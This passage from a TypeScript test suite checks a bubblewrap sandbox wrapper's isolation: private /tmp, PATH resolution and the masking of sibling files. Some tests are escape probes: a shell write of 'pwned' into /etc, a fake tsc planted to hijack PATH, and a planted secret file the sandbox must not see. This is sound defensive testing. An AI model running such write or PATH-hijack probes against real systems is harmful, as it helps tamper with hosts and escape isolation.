      wallClockTimeoutMs: 10_000,
      idleTimeoutMs: 5_000,
    });
    const elapsed = Date.now() - started;
    expect(elapsed).toBeLessThan(5_000);
    expect(noEmitRun.exitCode).not.toBe(0);
    const combined = `${noEmitRun.stdout}\n${noEmitRun.stderr}`;
    expect(combined).toMatch(/TS2375|exactOptionalPropertyTypes/i);

    // Write isolation still holds.
    const blockedWrite = wrapper.wrap({
      command: "/bin/sh",
      args: ["-c", "echo pwned > /etc/projectos-bwrap-v9-should-fail"],
    });
    const writeResult = await runWatchedProcess({
      command: blockedWrite.command,
      args: blockedWrite.args,
      cwd: root,
      env: blockedWrite.env,
      mode: "foreground",
      wallClockTimeoutMs: 5_000,
      idleTimeoutMs: 3_000,
    });
    expect(writeResult.exitCode).not.toBe(0);
  });

  it("keeps .bin→typescript symlink resolvable when only .bin is requested", () => {
    const host = mkdtempSync(join(tmpdir(), "pos-v9-symlink-"));
    const nodeModules = join(host, "node_modules");
    const bin = join(nodeModules, ".bin");
    const tsBin = join(nodeModules, "typescript", "bin");
    mkdirSync(bin, { recursive: true });
    mkdirSync(tsBin, { recursive: true });
    writeFileSync(
      join(tsBin, "tsc"),
      "#!/usr/bin/env node\nconsole.log('Version 0.0.0-test')\n",
      { mode: 0o755 },
    );
    symlinkSync(join("..", "typescript", "bin", "tsc"), join(bin, "tsc"));

    const result = buildBwrapArgv({
      command: "tsc",
      args: ["--version"],
      workspaceRoot: "/workspace/proj",
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: false,
      extraReadOnlyBinDirs: [bin],
      env: { PATH: "/usr/bin" },
    });
    const roDirs: string[] = [];
    for (let i = 0; i < result.args.length - 2; i += 1) {
      if (result.args[i] === "--ro-bind") roDirs.push(result.args[i + 1]!);
    }
    expect(roDirs).toContain(bin);
    expect(roDirs).toContain(nodeModules);
    expect(roDirs).toContain(tsBin);
  });
});

describe("V26 linux-bwrap PATH + /tmp + sibling-file isolation (host-dependent)", () => {
  function skipIfNoBwrap(): string | null {
    const cap = resolveOsSandboxCapability();
    if (cap.mode !== "linux-bwrap" || !cap.bwrapPath) {
      expect(["soft-policy", "macos-seatbelt"]).toContain(cap.mode);
      return null;
    }
    return cap.bwrapPath;
  }

  function isUsableBwrapFailure(stdout: string, stderr: string, spawnError?: string): boolean {
    const combined = `${stdout}\n${stderr}\n${spawnError ?? ""}`;
    return /operation not permitted|user namespace|ENOSYS|No new privileges/iu.test(
      combined,
    );
  }

  it("resolves real host tsc via bash -c (not fake 0.0.0-test / not command-not-found)", async () => {
    const bwrapPath = skipIfNoBwrap();
    if (!bwrapPath) return;
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);

    const root = mkdtempSync(join(tmpdir(), "pos-v26-tsc-path-"));
    // Plant a sibling /tmp fake tsc that would poison PATH if /tmp leaked.
    const sibling = mkdtempSync(join(tmpdir(), "pos-v26-fake-tsc-"));
    writeFileSync(
      join(sibling, "tsc"),
      "#!/bin/sh\necho 'Version 0.0.0-test'\n",
      { mode: 0o755 },
    );

    try {
      const argv = shellArgvForSandbox(
        [
          "command -v tsc",
          "tsc --version",
          // Sibling fake tsc dir must be invisible after --tmpfs /tmp.
          `test ! -e '${sibling}/tsc'`,
          "echo PATH_OK",
        ].join(" && "),
      );
      const built = buildBwrapArgv({
        command: argv.command,
        args: argv.args,
        workspaceRoot: root,
        bwrapPath,
        allowNetwork: false,
        extraReadOnlyBinDirs: [HOST_BIN],
        // Keep host PATH (node may live outside /usr/bin) but plant the fake
        // sibling first so a leaked /tmp bind would prefer Version 0.0.0-test.
        env: {
          ...process.env,
          PATH: `${sibling}${delimiter}${process.env.PATH ?? "/usr/bin:/bin"}`,
        },
        homeDir: root,
      });

      // Argv unit assertions: non-login -c + PATH setenv + private /tmp.
      expect(built.args).toContain("-c");
      expect(built.args).not.toContain("-lc");
      expect(built.args).toContain("--tmpfs");
      expect(built.args[built.args.indexOf("/tmp") - 1]).toBe("--tmpfs");
      expect(built.env.PATH?.startsWith(HOST_BIN)).toBe(true);

      const run = await runWatchedProcess({
        command: built.command,
        args: built.args,
        cwd: root,
        env: { ...process.env, ...built.env },
        mode: "foreground",
        wallClockTimeoutMs: 10_000,
        idleTimeoutMs: 5_000,
      });
      if (
        run.spawnError ||
        (run.exitCode !== 0 && run.exitCode !== null)
      ) {
        if (isUsableBwrapFailure(run.stdout, run.stderr, run.spawnError)) {
          return;
        }
      }

      expect(run.exitCode).toBe(0);
      const out = `${run.stdout}\n${run.stderr}`;
      expect(out).toContain(HOST_BIN);
      expect(out).toMatch(/Version\s+[1-9]/iu);
      expect(out).not.toMatch(/0\.0\.0-test/u);
      expect(out).not.toMatch(/command not found/iu);
      expect(out).toContain("PATH_OK");
    } finally {
      rmSync(root, { recursive: true, force: true });
      rmSync(sibling, { recursive: true, force: true });
    }
  });

  it("hides sibling /tmp dirs while keeping the active /tmp workspace writable", async () => {
    const bwrapPath = skipIfNoBwrap();
    if (!bwrapPath) return;

    const active = mkdtempSync(join(tmpdir(), "pos-v26-ws-"));
    const sibling = mkdtempSync(join(tmpdir(), "pos-v26-sib-tmp-"));
    writeFileSync(join(sibling, "secret.txt"), "LEAK\n", "utf8");
    writeFileSync(join(active, "marker.txt"), "active\n", "utf8");

    try {
      const built = buildBwrapArgv({
        command: "/bin/sh",
        args: [
          "-c",
          [
            `test -f '${active}/marker.txt'`,
            `echo rewritten > '${active}/marker.txt'`,
            `test ! -e '${sibling}/secret.txt'`,
            `test ! -d '${sibling}'`,
            "echo ok",
          ].join(" && "),
        ],
        workspaceRoot: active,
        bwrapPath,
        allowNetwork: false,
        homeDir: active,
      });

      // Workspace re-bound after --tmpfs /tmp.
      const tmpfsIdx = built.args.indexOf("/tmp");
      expect(built.args[tmpfsIdx - 1]).toBe("--tmpfs");
      const bindAfterTmp = built.args
        .slice(tmpfsIdx)
        .some((tok, i, arr) => tok === "--bind" && arr[i + 1] === active);
      expect(bindAfterTmp).toBe(true);

      const run = await runWatchedProcess({
        command: built.command,
        args: built.args,
        cwd: active,
        env: built.env,
        mode: "foreground",
        wallClockTimeoutMs: 10_000,
        idleTimeoutMs: 5_000,
      });
      if (
        run.spawnError ||
        (run.exitCode !== 0 && run.exitCode !== null)
      ) {
        if (isUsableBwrapFailure(run.stdout, run.stderr, run.spawnError)) {
          return;
        }
      }

      expect(run.exitCode).toBe(0);
      expect(run.stdout.trim()).toContain("ok");
      // Host still sees the sibling (isolation is inside sandbox only).
      expect(existsSync(join(sibling, "secret.txt"))).toBe(true);
      // Active workspace write persisted on host.
      expect(readFileSync(join(active, "marker.txt"), "utf8")).toContain(
        "rewritten",
      );
    } finally {
      rmSync(active, { recursive: true, force: true });
      rmSync(sibling, { recursive: true, force: true });
    }
  });

  it("exits 0 with sibling directory + regular file overlays (no Destination is not a directory)", async () => {
    const bwrapPath = skipIfNoBwrap();
    if (!bwrapPath) return;

    // Parent must live OUTSIDE /tmp: V26's private --tmpfs /tmp would otherwise
    // erase sibling paths before the file/dir overlays are applied.
    const parent = mkdtempSync(join("/var/tmp", "pos-v26-sib-mix-"));
    const active = join(parent, "active");
    const peerDir = join(parent, "peer-dir");
    const peerFile = join(parent, "fetch-log.cjs");
    mkdirSync(active, { recursive: true });
    mkdirSync(peerDir, { recursive: true });
    writeFileSync(peerFile, "module.exports = 1;\n", "utf8");
    writeFileSync(join(peerDir, "x.txt"), "peer\n", "utf8");
    writeFileSync(join(active, "ok.txt"), "ok\n", "utf8");

    try {
      // Prove the V25 failure mode: --tmpfs on a regular file crashes bwrap.
      const broken = buildBwrapArgv({
        command: "/bin/true",
        args: [],
        workspaceRoot: active,
        bwrapPath,
        allowNetwork: false,
        homeDir: active,
        siblingHideOverlays: [
          { path: peerDir, kind: "tmpfs" },
          { path: peerFile, kind: "tmpfs" },
        ],
      });
      const brokenRun = await runWatchedProcess({
        command: broken.command,
        args: broken.args,
        cwd: active,
        env: broken.env,
        mode: "foreground",
        wallClockTimeoutMs: 5_000,
        idleTimeoutMs: 3_000,
      });
      if (
        !brokenRun.spawnError &&
        !isUsableBwrapFailure(
          brokenRun.stdout,
          brokenRun.stderr,
          brokenRun.spawnError,
        )
      ) {
        expect(brokenRun.exitCode).not.toBe(0);
        expect(`${brokenRun.stderr}\n${brokenRun.stdout}`).toMatch(
          /Destination is not a directory|Not a directory/iu,
        );
      }

      const fixed = buildBwrapArgv({
        command: "/bin/sh",
        args: [
          "-c",
          [
            `test -f '${active}/ok.txt'`,
            `test ! -f '${peerDir}/x.txt'`,
            // Masked file is empty (ro-bind /dev/null) or unreadable as JS.
            `! grep -q 'module.exports' '${peerFile}' 2>/dev/null`,
            "echo ok",
          ].join(" && "),
        ],
        workspaceRoot: active,
        bwrapPath,
        allowNetwork: false,
        homeDir: active,
        siblingHideOverlays: [
          { path: peerDir, kind: "tmpfs" },
          { path: peerFile, kind: "ro-bind-null" },
        ],
      });

      expect(fixed.args).toContain("/dev/null");
      const nullIdx = fixed.args.indexOf("/dev/null");
      expect(fixed.args[nullIdx - 1]).toBe("--ro-bind");
      expect(fixed.args[nullIdx + 1]).toBe(peerFile);
      // Must not tmpfs the regular file.
      for (let i = 0; i < fixed.args.length - 1; i += 1) {
        if (fixed.args[i] === "--tmpfs") {
          expect(fixed.args[i + 1]).not.toBe(peerFile);
        }
      }

      const run = await runWatchedProcess({
        command: fixed.command,
        args: fixed.args,
        cwd: active,
        env: fixed.env,
        mode: "foreground",
        wallClockTimeoutMs: 10_000,
        idleTimeoutMs: 5_000,
      });
      if (
        run.spawnError ||
        (run.exitCode !== 0 && run.exitCode !== null)
      ) {
        if (isUsableBwrapFailure(run.stdout, run.stderr, run.spawnError)) {
          return;
        }
      }

      expect(run.exitCode).toBe(0);
      expect(`${run.stderr}\n${run.stdout}`).not.toMatch(
        /Destination is not a directory/iu,
      );
      expect(run.stdout.trim()).toContain("ok");
    } finally {
      rmSync(parent, { recursive: true, force: true });
    }
  });
});
